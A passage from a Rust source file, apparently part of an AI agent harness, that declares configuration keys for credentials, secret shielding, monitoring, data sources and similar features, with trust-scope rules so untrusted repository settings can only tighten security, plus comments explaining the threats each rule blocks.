    /// the safe value, so this is the one boolean whose safe spelling is not `false`.
    SecretShieldingPatterns => "secret-shielding.patterns",
        Monotonicity::BoolSafe(true),
        // absent floor: the backstop is opt-in, so `true` is not the default.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[[secret-shielding.secrets]]` sources — the host-secret ingestion oracle
    /// if a repository may name arbitrary host paths.
    ///
    /// # Why this is `Unordered` and not `GrowIsRelaxing`
    ///
    /// The first draft classified it as `GrowIsRelaxing` by analogy with
    /// `rw-paths`, and its own test caught the mistake: with no trusted scope
    /// present the lattice clamped a repo's `from-files = [".env"]` to the empty
    /// list, so a project could never declare a secret source at all — breaking the
    /// documented feature (`Configuration.md`: *"Repo / repo-user scope **may**
    /// reference only paths that are workspace-relative…"*, and *"the `secrets`
    /// list is **accumulated** across layers"*).
    ///
    /// The analogy was wrong because the two lists carry opposite risk. Adding an
    /// `rw-paths` entry **widens** what the agent can write, so growth is
    /// relaxation. Adding a secret source **widens what the proxy shields**, which
    /// is strictly safer; the danger is the *shape* of each entry — a
    /// `~/.ssh/id_rsa` from repo scope turns the proxy into a host-secret
    /// ingestion oracle — and that is governed per-entry by
    /// [`classify_path_source`] rather than by a count. So there is no lattice
    /// order here, and the control is the tier check.
    SecretShieldingSources => "secret-shielding.secrets",
        Monotonicity::Unordered,
        // absent floor: accumulated across layers; governed per entry by shape.
        AbsentFloor::LowerScopeStands,
        GrantFloor::WorkspaceRelativeOnly { refusal: FloorRefusalKind::UntrustedSecretSourceForbidden };
    /// The monitoring / request-capture profile — the other half of R3.
    MonitoringProfile => "monitoring.profile",
        Monotonicity::Ladder(&["disabled", "degraded", "default", THIRD_PARTY_MONITORING_PROFILE]),
        // absent floor: no default profile; the grant floor pins it.
        AbsentFloor::LowerScopeStands,
        GrantFloor::Pin { required: THIRD_PARTY_MONITORING_PROFILE, refusal: FloorRefusalKind::ThirdPartyMonitoringRequired };
    /// The plaintext request/response artifact writer (N8).
    MonitoringPlaintextArtifacts => "monitoring.plaintext-artifacts",
        Monotonicity::BoolSafe(false),
        // absent floor: the plaintext writer is off by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartyPlaintextArtifactsForbidden };
    /// Raw LLM request/response body capture.
    MonitoringRecordLlmBodies => "monitoring.record-llm-bodies",
        Monotonicity::BoolSafe(false),
        // absent floor: raw body capture is off by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartyPlaintextArtifactsForbidden };
    /// The full LLM traffic in the session's AHR file (`specs/Halt-Discovery.md`
    /// § "LLM traffic capture in AHR"). The same complete payloads as
    /// `record-llm-bodies`, so the same lattice and the same grant pin.
    MonitoringRecordLlmTrafficInAhr => "monitoring.record-llm-traffic-in-ahr",
        Monotonicity::BoolSafe(false),
        // absent floor: the AHR traffic capture is off by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartyPlaintextArtifactsForbidden };
    /// The per-session cap on that capture. A byte size, which the floor's value
    /// domain renders as text, so it is unordered: reported by
    /// `--explain-security`, never clamped. Raising it widens nothing a
    /// lower-trust scope could not already reach, because only a trusted scope
    /// can turn the capture on (`record-llm-traffic-in-ahr` is `BoolSafe(false)`
    /// with the safe value as its default).
    MonitoringLlmTrafficMaxBytes => "monitoring.llm-traffic-max-bytes",
        Monotonicity::Unordered,
        // absent floor: the default (2 GiB) is not the smallest size.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// The session trust class — "third-party mode" in the deliverable's list.
    SessionTrustClass => "session.trust-class",
        Monotonicity::Ladder(&[
            crate::session_trust::SessionTrustClass::TRUSTED_LOCAL_ID,
            crate::session_trust::SessionTrustClass::THIRD_PARTY_NO_STORE_ID,
        ]),
        // absent floor: THE ledger positive control: with no grant and no stricter trusted scope, a repo-scope `trusted-local` request IS honoured.
        AbsentFloor::LowerScopeStands,
        GrantFloor::Pin {
            required: crate::session_trust::SessionTrustClass::THIRD_PARTY_NO_STORE_ID,
            refusal: FloorRefusalKind::ThirdPartyTrustClassRelaxation,
        };
    /// `[branch] pre-create` — arbitrary code from the workspace.
    BranchPreCreate => "branch.pre-create",
        Monotonicity::Unordered,
        // absent floor: no ordering over command text.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly { refusal: FloorRefusalKind::ThirdPartyRepoHookForbidden };
    /// `[branch] post-create`.
    BranchPostCreate => "branch.post-create",
        Monotonicity::Unordered,
        // absent floor: no ordering over command text.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly { refusal: FloorRefusalKind::ThirdPartyRepoHookForbidden };
    /// `[extensions] default` (EX3).
    ExtensionsDefault => "extensions.default",
        Monotonicity::GrowIsRelaxing,
        // absent floor: `ah_extensions::floor` owns this key at Extra-name granularity.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[extensions.trust] unsigned` (EX7). The rungs are the config tokens of
    /// [`crate::extensions::UnsignedTrustPolicy`], weakest first; a rung spelled
    /// differently from its token is off the ladder and silently unordered.
    ExtensionsTrustUnsigned => "extensions.trust.unsigned",
        Monotonicity::Ladder(&["allow", "warn", "refuse"]),
        // absent floor: the install-trust default is not the strictest rung.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[extensions.trust] require-signature` (EX7).
    ExtensionsTrustRequireSignature => "extensions.trust.require-signature",
        Monotonicity::BoolSafe(true),
        // absent floor: signature enforcement is opt-in.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[network] allow-dynamic-domains` (EG0).
    NetworkAllowDynamicDomains => "network.allow-dynamic-domains",
        Monotonicity::BoolSafe(false),
        // absent floor: the egress broker is disarmed by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartyNetworkBrokeredOnly };
    /// `[credentials] storage` — where BYOS credential material lives (TPWI M18).
    ///
    /// The ladder is [`crate::credential_storage::CredentialStorageMode::ALL`],
    /// weakest first; the two transcriptions are diffed as sequences by
    /// `the_mode_order_and_the_policy_floor_ladder_agree` rather than by eye.
    ///
    /// # Why `LowerScopeStands` and not `SafeValueIsTheDefault`
    ///
    /// **Stated, not inferred** — M17's own lesson. The key's default is
    /// `os-keychain`, a *middle* rung, so neither `AbsentFloor` variant is the
    /// default: `SafeValueIsTheDefault` would clamp a lone untrusted `plaintext`
    /// up to `broker-only`, enabling the broker profile for a session nobody
    /// configured it for, which is exactly the mistake M17 made with
    /// `secret-shielding.mode` and caught with its own positive control. So the
    /// lattice lets a lone request stand and the refusal comes from the two rules
    /// a per-key lattice cannot express — a trusted requesting scope and an
    /// explicit acknowledgement — in
    /// [`crate::credential_storage::resolve_credential_storage`].
    CredentialsStorage => "credentials.storage",
        Monotonicity::Ladder(&["plaintext", "encrypted-file", "os-keychain", "broker-only"]),
        // absent floor: the default is `os-keychain`, a middle rung, so there is
        // no safe value the lattice may substitute; see above.
        AbsentFloor::LowerScopeStands,
        GrantFloor::Forbid {
            forbidden: "plaintext",
            floor: "broker-only",
            refusal: FloorRefusalKind::ThirdPartyPlaintextCredentialStorageForbidden,
        };
    /// `[credentials] broker-isolation` — whether the credential broker runs in
    /// its own security context (TPWI M18 deliverables 2 and 3).
    ///
    /// `false` is a **single-UID launch**: the broker and the agent share a UID, so
    /// the agent can `ptrace` it, read its `/proc`, and open its admin socket. That
    /// is forbidden under a grant, whoever asks.
    CredentialsBrokerIsolation => "credentials.broker-isolation",
        Monotonicity::BoolSafe(true),
        // absent floor: an ordinary local session does not run a separate broker
        // account, so `true` is not this key's default and a repo writing `false`
        // is not relaxing a default. The grant floor pins it.
        AbsentFloor::LowerScopeStands,
        GrantFloor::PinBool {
            required: true,
            refusal: FloorRefusalKind::ThirdPartySingleUidLaunchForbidden,
        };
    /// `[credentials] native-projection` — projecting the provider credential into
    /// `$AH_HOME/agents/<agent>/…` so a native agent finds it where it expects
    /// (TPWI M18 deliverable 6).
    ///
    /// Under a grant this is forbidden unless that provider/version has a reviewed
    /// proof the credential is unreadable by agent or tool code. No such proof
    /// exists for any provider today, so the floor is an unconditional pin to
    /// `false` rather than a knob a reviewer can flip in config — a reviewed
    /// exemption has to arrive as code, in the projection path, next to the
    /// evidence for it.
    CredentialsNativeProjection => "credentials.native-projection",
        Monotonicity::BoolSafe(false),
        // absent floor: projection is what `ah agent start` does today for a native
        // agent that needs a credential file, so `false` is NOT the default and a
        // lower-trust `true` relaxes nothing. The grant floor pins it.
        AbsentFloor::LowerScopeStands,
        GrantFloor::PinBool {
            required: false,
            refusal: FloorRefusalKind::ThirdPartyNativeCredentialProjectionForbidden,
        };
    /// `[credentials] storage-path` — where the credentials registry
    /// (`accounts.toml`, `keys/`) is read and written. Honoured only from
    /// trusted scopes: a cloned repository's `.agents/config.toml` could
    /// otherwise point it at a directory it controls, so `ah credentials add`
    /// writes a new credential there or a launch reads a planted registry
    /// (`issues/2026-10-27-repository-configuration-can-redirect-the-credential-registry-and-weaken-its-encryption.org`,
    /// decided 2026-11-16).
    CredentialsStoragePath => "credentials.storage-path",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the OS default location; an untrusted value is ignored
        // whether or not a trusted scope named one.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.minting] on-demand-accounts` — the accounts this device's
    /// daemon may mint a credential in unattended. Trusted scopes only:
    /// `Vault-Account-Credentials-Operations.md` restricts it to this device's
    /// user configuration.
    CredentialsMintingOnDemandAccounts => "credentials.minting.on-demand-accounts",
        Monotonicity::TrustedScopesOnly,
        // absent floor: empty (no account is minted unattended).
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.passkey-import] enabled` — whether the operator may import
    /// passkeys into the vault (`specs/Passkey-Credential-Importer.md` § Policy;
    /// PCI-M1). Trusted scopes only: the spec says only the operator's personal
    /// configuration enables it and a project configuration cannot turn it on
    /// for a user who did not, so a repository's value is ignored either way.
    CredentialsPasskeyImportEnabled => "credentials.passkey-import.enabled",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the reader's default is `false` (the importer is off).
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.passkey-unattended] <provider>` — whether the vault-backed
    /// authenticator may sign an unattended login for one provider
    /// (`specs/Passkey-Credential-Importer.md` § Policy, decision 5). The
    /// provider token is a template (`*`): [`classify_key`] maps every
    /// `credentials.passkey-unattended.<provider>` spelling onto this key.
    /// Trusted scopes only, like the importer key.
    CredentialsPasskeyUnattended => "credentials.passkey-unattended.*",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the reader's default is `false` for every provider.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.crypto] memory-kib` — the Argon2id memory cost of a written
    /// encrypted key. A lower-trust scope may only raise it.
    CredentialsCryptoMemoryKib => "credentials.crypto.memory-kib",
        Monotonicity::AtLeast,
        // absent floor: the default cost ([`ARGON2ID_DEFAULT_MEMORY_KIB`]).
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[credentials.crypto] iterations` — the Argon2id time cost. Raise only.
    CredentialsCryptoIterations => "credentials.crypto.iterations",
        Monotonicity::AtLeast,
        // absent floor: the default ([`ARGON2ID_DEFAULT_ITERATIONS`]).
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[credentials.crypto] parallelism` — the Argon2id lanes. Raise only.
    CredentialsCryptoParallelism => "credentials.crypto.parallelism",
        Monotonicity::AtLeast,
        // absent floor: the default ([`ARGON2ID_DEFAULT_PARALLELISM`]).
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `agent-session-user` (M13) — no ordering over account names, so disclosure
    /// plus a pin rather than a clamp.
    AgentSessionUser => "agent-session-user",
        Monotonicity::Unordered,
        // absent floor: no ordering over account names; disclosed and pinned, never clamped.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly { refusal: FloorRefusalKind::ThirdPartyRepoHookForbidden };
    /// `[repo.llm-policy] allowed-providers` (RAR2, `RAR-AREQ1`) — the upstream
    /// providers allowed to see a repository's code. Layers intersect; an
    /// untrusted repository scope may only narrow.
    RepoLlmPolicyAllowedProviders => "repo.llm-policy.allowed-providers",
        Monotonicity::Intersection { agent_qualified_tokens: false },
        // absent floor: an absent key is unrestricted, so a lone repo-scope list
        // narrows from everything and stands.
        AbsentFloor::LowerScopeStands,
        // A grant constrains *where* the session runs, not which provider a
        // repository's owner approved; the lattice is the whole rule.
        GrantFloor::LatticeOnly;
    /// `[repo.llm-policy] allowed-accounts` (RAR2, `RAR-AREQ2`) — the named
    /// accounts allowed to see a repository's code. Layers intersect; an
    /// untrusted repository scope may only narrow.
    RepoLlmPolicyAllowedAccounts => "repo.llm-policy.allowed-accounts",
        Monotonicity::Intersection { agent_qualified_tokens: true },
        // absent floor: unrestricted when absent, as above.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repo.llm-policy] classification` — a routing-rule match attribute,
    /// honoured only from trusted scopes (the spoofing guard of
    /// `Credentials-Management.md` §"Trust boundary on match attributes").
    RepoLlmPolicyClassification => "repo.llm-policy.classification",
        Monotonicity::TrustedScopesOnly,
        // absent floor: no default classification; an untrusted value is ignored
        // whether or not a trusted scope named one.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repo.llm-policy] organization` — routing-rule match attribute, trusted
    /// scopes only.
    RepoLlmPolicyOrganization => "repo.llm-policy.organization",
        Monotonicity::TrustedScopesOnly,
        // absent floor: no default organization (the resolver derives one from the remote).
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repo.llm-policy] tags` — routing-rule match attribute, trusted scopes
    /// only.
    RepoLlmPolicyTags => "repo.llm-policy.tags",
        Monotonicity::TrustedScopesOnly,
        // absent floor: no default tags.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-policy.<account>] allowed-classifications`
    /// (`specs/Fleet-Account-Repo-Policy.md`, P1; FP3): the repository classes
    /// an account may see. The account token is a template (`*`):
    /// [`classify_key`] maps every `credentials.account-policy.<token>.<field>`
    /// spelling onto these keys, and [`crate::account_policy`] folds their
    /// layers. Layers intersect, every layer narrowing: account policy only
    /// ever removes an account from repositories (P2's deny-elsewhere), so no
    /// layer, trusted or not, can lift what another restricts.
    CredentialsAccountPolicyAllowedClassifications =>
        "credentials.account-policy.*.allowed-classifications",
        Monotonicity::Intersection { agent_qualified_tokens: false },
        // absent floor: an account without a policy is unrestricted (P1).
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-policy.<account>] allowed-organizations` (FP3).
    CredentialsAccountPolicyAllowedOrganizations =>
        "credentials.account-policy.*.allowed-organizations",
        Monotonicity::Intersection { agent_qualified_tokens: false },
        // absent floor: unrestricted when absent, as above.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-policy.<account>] allowed-tags` (FP3).
    CredentialsAccountPolicyAllowedTags => "credentials.account-policy.*.allowed-tags",
        Monotonicity::Intersection { agent_qualified_tokens: false },
        // absent floor: unrestricted when absent, as above.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-policy.<account>] allowed-repos` (FP3).
    CredentialsAccountPolicyAllowedRepos => "credentials.account-policy.*.allowed-repos",
        Monotonicity::Intersection { agent_qualified_tokens: false },
        // absent floor: unrestricted when absent, as above.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-policy.<account>] denied-repos` (FP3): repository
    /// ids the account may never see. Adding an entry tightens; layers union.
    CredentialsAccountPolicyDeniedRepos => "credentials.account-policy.*.denied-repos",
        Monotonicity::GrowIsTightening,
        // absent floor: an absent deny list is empty (P2).
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] agent-access` (SDS7, `SDS-AREQ2`): whether a
    /// session may be granted the source at all. The source name is a
    /// template (`*`): [`classify_key`] maps every
    /// `data-sources.<source>.<field>` spelling onto these keys, and
    /// [`crate::data_sources`] folds their layers with [`narrow_layer`].
    DataSourceAgentAccess => "data-sources.*.agent-access",
        Monotonicity::Ladder(&["granted", "never"]),
        // absent floor: the default is `never` (a source is offered to agents
        // only when the user's own configuration says so), which is also the
        // strictest rung.
        AbsentFloor::SafeValueIsTheDefault,
        // A third-party grant constrains where a session runs, not which of the
        // user's data the user chose to offer; the lattice is the whole rule.
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] allowed-providers` (SDS7, `SDS-AREQ3`): the LLM
    /// providers the source's content may reach, in the vocabulary of
    /// `repo.llm-policy.allowed-providers` plus `custom:<id>`. Layers intersect.
    DataSourceAllowedProviders => "data-sources.*.allowed-providers",
        Monotonicity::Intersection { agent_qualified_tokens: false },
        // absent floor: an absent key is unrestricted.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] allowed-accounts` (SDS7, `SDS-AREQ3`). Layers
    /// intersect; `claude:personal` is inside a set holding `personal`.
    DataSourceAllowedAccounts => "data-sources.*.allowed-accounts",
        Monotonicity::Intersection { agent_qualified_tokens: true },
        // absent floor: an absent key is unrestricted.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] human-access` (SDS6, `SDS-AREQ8`).
    DataSourceHumanAccess => "data-sources.*.human-access",
        Monotonicity::Ladder(&["open", "step-up", "locked"]),
        // absent floor: the default is `open`, the weakest rung.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] masking` (SDS6, `SDS-AREQ7`).
    DataSourceMasking => "data-sources.*.masking",
        Monotonicity::BoolSafe(true),
        // absent floor: masking is on by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] read-budget.sessions-per-hour` (SDS6).
    DataSourceReadBudgetSessions => "data-sources.*.read-budget.sessions-per-hour",
        Monotonicity::AtMost,
        // absent floor: the default is a number the lattice does not know;
        // `crate::data_sources` starts every fold from it.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] read-budget.snippets-per-hour` (SDS6).
    DataSourceReadBudgetSnippets => "data-sources.*.read-budget.snippets-per-hour",
        Monotonicity::AtMost,
        // absent floor: as for sessions-per-hour.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[data-sources.<source>] read-budget.bytes-per-hour` (SDS6).
    DataSourceReadBudgetBytes => "data-sources.*.read-budget.bytes-per-hour",
        Monotonicity::AtMost,
        // absent floor: as for sessions-per-hour.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[data-sources."directory:<name>"] writable` (SDS7, `SDS-AREQ10`):
    /// whether a granted directory may be exposed read-write.
    DataSourceWritable => "data-sources.*.writable",
        Monotonicity::BoolSafe(false),
        // absent floor: a directory is read-only by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[data-sources."endpoint:<name>"] read-only` (SDS10, `SDS-AREQ11`):
    /// whether the endpoint's broker refuses every operation that may write.
    DataSourceReadOnly => "data-sources.*.read-only",
        Monotonicity::BoolSafe(true),
        // absent floor: an endpoint is read-only by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[data-sources."endpoint:<name>"] allow-dynamic` (SDS10): whether the
    /// agent may ask a human to approve an operation outside the allowlist.
    DataSourceAllowDynamic => "data-sources.*.allow-dynamic",
        Monotonicity::BoolSafe(false),
        // absent floor: no dynamic requests by default.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[data-sources."endpoint:<name>"] allowed-operations` (SDS10): adding
    /// an operation relaxes, so a narrow-only layer may only remove entries.
    DataSourceAllowedOperations => "data-sources.*.allowed-operations",
        Monotonicity::GrowIsRelaxing,
        // absent floor: absent admits nothing (`crate::data_sources` starts
        // every fold from the empty list), which is also the strictest value.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[data-sources."endpoint:<name>"] read-budget.rows-per-hour` (SDS10).
    DataSourceReadBudgetRows => "data-sources.*.read-budget.rows-per-hour",
        Monotonicity::AtMost,
        // absent floor: as for sessions-per-hour.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[step-up] methods` (SDS6): adding a method relaxes.
    StepUpMethods => "step-up.methods",
        Monotonicity::GrowIsRelaxing,
        // absent floor: the default is every method, not the empty list.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[step-up] lifetime` (SDS6), in seconds: a longer grant relaxes.
    StepUpLifetime => "step-up.lifetime",
        Monotonicity::AtMost,
        // absent floor: the default (15 minutes) is not the shortest lifetime.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[breakage-reports] enabled` (`specs/Breakage-Ingestion-API.md`
    /// § Configuration keys): whether this installation sends breakage reports
    /// to the Agent Harbor maintainers. A repository's `.agents/config.toml`
    /// may turn reporting off, never on.
    BreakageReportsEnabled => "breakage-reports.enabled",
        Monotonicity::BoolSafe(false),
        // absent floor: reporting is off by default, which is its safe value.
        AbsentFloor::SafeValueIsTheDefault,
        // Consent is the operator's; a third-party grant neither gives nor
        // needs it, so the lattice is the whole rule.
        GrantFloor::LatticeOnly;
    /// `[breakage-reports] dry-run`: build and log reports, never send them.
    ///
    /// Not one of the spec's original three keys. Under ordinary precedence a
    /// repository's `dry-run = false` would override the operator's own
    /// `dry-run = true` and start sending, which is the same "a repository
    /// enables reporting" hole as `enabled`, so it gets the same lattice with
    /// the safe value reversed.
    BreakageReportsDryRun => "breakage-reports.dry-run",
        Monotonicity::BoolSafe(true),
        // absent floor: the default is `false`, not the safe `true`; with no
        // trusted value there is nothing to be stricter than.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[breakage-reports] endpoint`: the ingest URL, which also receives the
    /// installation token. Honoured only from trusted scopes, so a repository
    /// cannot point the token at its own server.
    BreakageReportsEndpoint => "breakage-reports.endpoint",
        Monotonicity::TrustedScopesOnly,
        // absent floor: an untrusted value is ignored whether or not a trusted
        // scope named one; the compiled-in default then stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[breakage-reports] subsystems`: the subsystems allowed to report.
    /// Adding one relaxes, so an untrusted scope may only remove entries.
    BreakageReportsSubsystems => "breakage-reports.subsystems",
        Monotonicity::GrowIsRelaxing,
        // absent floor: the default is every registered subsystem, the widest
        // value, not the empty list.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[semantic-index] embedding-endpoint` (`specs/Semantic-Index.md`
    /// SI-AREQ6): the embeddings endpoint that receives the repository's
    /// document text. Honoured only from trusted scopes, so a cloned
    /// repository cannot send its documents, or the key below, to a server
    /// of its choosing.
    SemanticIndexEmbeddingEndpoint => "semantic-index.embedding-endpoint",
        Monotonicity::TrustedScopesOnly,
        // absent floor: an untrusted value is ignored whether or not a
        // trusted scope named one; with none, there is no endpoint.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[semantic-index] embedding-api-key-env`: the environment variable
    /// whose value is sent to the endpoint as its bearer token. Trusted
    /// scopes only, the rule of the `[telemetry.otel]` credential
    /// references: a repository must not choose which of the user's
    /// variables is sent.
    SemanticIndexEmbeddingApiKeyEnv => "semantic-index.embedding-api-key-env",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[semantic-index] embedding-api-key-file`: the file whose content is
    /// the bearer token. Trusted scopes only, as `embedding-api-key-env`.
    SemanticIndexEmbeddingApiKeyFile => "semantic-index.embedding-api-key-file",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-limits.fallback-exercise] device-class`
    /// (`specs/Account-Limits-Dashboard.md` § Collector health, "Fallback
    /// exercise"; milestone AL23): whether this device is a development
    /// machine, whose default exercise ratio is above zero. A development
    /// class means more unattended provider traffic from the operator's
    /// accounts, so a repository's `.agents/config.toml` may only set
    /// `production`.
    AccountLimitsFallbackExerciseDeviceClass =>
        "credentials.account-limits.fallback-exercise.device-class",
        Monotonicity::Ladder(&["development", "production"]),
        // absent floor: `production` is both the default and the safe rung.
        AbsentFloor::SafeValueIsTheDefault,
        // A third-party grant has nothing to say about the operator's own
        // limit collection.
        GrantFloor::LatticeOnly;
    /// `[credentials.account-limits.fallback-exercise] ratio` (milestone
    /// AL23): the probability that a successful scheduled refresh also runs
    /// a fallback collector. The macro has no numeric order, so the value of
    /// an untrusted scope is ignored outright and reported.
    AccountLimitsFallbackExerciseRatio =>
        "credentials.account-limits.fallback-exercise.ratio",
        Monotonicity::TrustedScopesOnly,
        // absent floor: an untrusted value is ignored whether or not a trusted
        // scope named one; the device class's default then stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-limits.probe] enabled`
    /// (`specs/Account-Limits-Dashboard.md` § "Staleness-triggered refresh
    /// and the setup-token probe"; milestone AL25): unattended setup-token
    /// probes, which spend model quota. A repository may turn them off,
    /// never on.
    AccountLimitsProbeEnabled => "credentials.account-limits.probe.enabled",
        Monotonicity::BoolSafe(false),
        // absent floor: with no trusted value an untrusted `true` is clamped
        // to the safe `false`; the resolver then applies the device class's
        // default (`resolve_probe`), so the clamp never turns probes on.
        AbsentFloor::SafeValueIsTheDefault,
        // The operator's own limit collection; no grant is involved.
        GrantFloor::LatticeOnly;
    /// `[credentials.account-limits.probe] min-interval` (AL25): a shorter
    /// interval spends more quota, and the macro has no duration order, so
    /// an untrusted scope's value is ignored and reported.
    AccountLimitsProbeMinInterval => "credentials.account-limits.probe.min-interval",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the device class's default stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-limits.probe] stale-after` (AL25): a lower
    /// threshold probes sooner, so trusted scopes only.
    AccountLimitsProbeStaleAfter => "credentials.account-limits.probe.stale-after",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the device class's default stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-limits.probe] max-per-day` (AL25): a higher
    /// count probes more, so trusted scopes only (`AtMost` would let a
    /// repository's value stand when no trusted scope named one).
    AccountLimitsProbeMaxPerDay => "credentials.account-limits.probe.max-per-day",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the device class's default stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.account-limits.probe] exclude-accounts` (AL25): the
    /// accounts never probed. Adding one tightens, so a repository may only
    /// add entries.
    AccountLimitsProbeExcludeAccounts => "credentials.account-limits.probe.exclude-accounts",
        Monotonicity::GrowIsTightening,
        // absent floor: the default is the empty list; a repository's
        // additions stand.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[screen-activity] paused` (SDS15; `specs/Screen-Activity-Archive.md`
    /// § "Capture building blocks as implemented (SDS15)"): no capture
    /// building block reads the screen while it is true. A repository or
    /// workspace layer may pause capture, never resume it.
    ScreenActivityPaused => "screen-activity.paused",
        Monotonicity::BoolSafe(true),
        // absent floor: the default is `false` (capture runs once its owner
        // turned it on), not the safe `true`.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[screen-activity.exclusions] deny-apps` (SDS15): applications never
    /// captured. Adding one tightens, so a narrow-only layer may only add.
    ScreenActivityDenyApps => "screen-activity.exclusions.deny-apps",
        Monotonicity::GrowIsTightening,
        // absent floor: the default is the empty list.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[screen-activity.exclusions] deny-urls` (SDS15): URL patterns whose
    /// browser windows are never captured. Adding one tightens.
    ScreenActivityDenyUrls => "screen-activity.exclusions.deny-urls",
        Monotonicity::GrowIsTightening,
        // absent floor: the default is the empty list.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[anti_halting.proxy_silence] on_silence` (HD-AREQ2/HD-AREQ3,
    /// `specs/Halt-Discovery.md` § "Session silence detection" and
    /// § "Investigation of silent sessions").
    ///
    /// `notify` records the silence incident and delivers it. `investigate`
    /// **launches a new agent session** on a budget, which reads the stalled
    /// session's evidence and files issues into a repository. A repository's
    /// own `.agents/config.toml` deciding that a silence spawns agents and
    /// writes issues is precisely what the monotonic floor exists to bound,
    /// so only a trusted scope may ask for it.
    ///
    /// Settled before H4 ships rather than after: the key is accepted today
    /// (and reported as not-yet-honoured), and a floor added after the
    /// behaviour exists would be a floor added after the window it guards.
    AntiHaltingProxySilenceOnSilence => "anti_halting.proxy_silence.on_silence",
        Monotonicity::Ladder(&["investigate", "notify"]),
        // absent floor: `notify` is both the default and the safe rung.
        AbsentFloor::SafeValueIsTheDefault,
        // A third-party grant adds nothing the lattice does not already say:
        // `investigate` is unreachable from any untrusted scope either way.
        GrantFloor::LatticeOnly;
    /// The kebab spelling of [`Self::AntiHaltingProxySilenceOnSilence`]'s
    /// table.
    ///
    /// `[anti_halting]` is read under either spelling
